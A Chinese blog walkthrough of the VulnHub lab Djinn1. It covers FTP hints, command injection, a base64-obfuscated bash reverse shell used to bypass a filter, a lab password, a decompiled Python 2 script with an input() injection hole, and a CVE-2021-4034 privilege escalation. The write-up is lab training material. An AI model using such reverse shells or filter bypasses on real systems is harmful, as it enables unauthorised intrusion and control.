---
title: "VulnHub · Djinn1"
published: 2024-10-11T12:58:00.000+00:00
description: "FTP： 这里有几个信息，1337端口？nitish81299、nitu:81299 HTTP： 命令执行： 用burp抓包可以发现是个重定向： 反弹shell，弹了半天，弹不动，后面看了一下，这里是过滤了，得用base64绕过： 发现SU"
category: "VulnHub"
tags: ["Linux", "Web漏洞", "Bypass"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透

FTP：

![](./img-04.webp)

这里有几个信息，1337端口？nitish81299、nitu:81299

![](./img-05.webp)

HTTP：

![](./img-06.webp)

命令执行：

![](./img-07.webp)

![](./img-08.webp)

用burp抓包可以发现是个重定向：

![](./img-09.webp)

反弹shell，弹了半天，弹不动，后面看了一下，这里是过滤了，得用base64绕过：

```
echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjUuNjYvODg4OCAwPiYxCg==" | base64 -d | bash
```

![](./img-10.webp)

## 提权

![](./img-11.webp)

发现SUID，不过不是root的，并且没有执行权限，看样子得提权到nitish才行：

![](./img-12.webp)

然后在nitish的家目录下面找到密码：

nitish:p4ssw0rdStr3r0n9

![](./img-13.webp)

切换到sam用户，用gtfobin的方法，这里都执行失败了，

![](./img-14.webp)

这里又有一个坑，使用-h看到的参数里面都没法执行成功：

![](./img-15.webp)

但是man可以：

![](./img-16.webp)

然后就是，随便带一个参数就可以提权：

![](./img-17.webp)

sudo提权这里不知道怎么利用：

![](./img-18.webp)

去sam家目录下面翻查，有一个.pyc的文件：

![](./img-19.webp)

传出来：

![](./img-20.webp)

![](./img-21.webp)

反编译：

[https://tool.lu/pyc/](https://tool.lu/pyc/)

![](./img-22.webp)

```
#!/usr/bin/env python
# visit https://tool.lu/pyc/ for more information
# Version: Python 2.7

from getpass import getuser
from os import system
from random import randint

def naughtyboi():
    print 'Working on it!! '


def guessit():
    num = randint(1, 101)
    print 'Choose a number between 1 to 100: '
    s = input('Enter your number: ')
    if s == num:
        system('/bin/sh')
    else:
        print 'Better Luck next time'


def readfiles():
    user = getuser()
    path = input('Enter the full of the file to read: ')
    print 'User %s is not allowed to read %s' % (user, path)


def options():
    print 'What do you want to do ?'
    print '1 - Be naughty'
    print '2 - Guess the number'
    print '3 - Read some damn files'
    print '4 - Work'
    choice = int(input('Enter your choice: '))
    return choice


def main(op):
    if op == 1:
        naughtyboi()
    elif op == 2:
        guessit()
    elif op == 3:
        readfiles()
    elif op == 4:
        print 'work your ass off!!'
    else:
        print 'Do something better with your life'

if __name__ == '__main__':
    main(options())
```

大概看一下，可以知道整个逻辑，当输入的内容等于num的时候，执行/bin/sh，那么这里其实理论上运气足够好，或者写个脚本一直怼着一个数字跑，应该是可以直接拿到shell的，但是这种方法明显不靠谱，在这里python2中，

![](./img-23.webp)

2021-4034秒了：

![](./img-24.webp)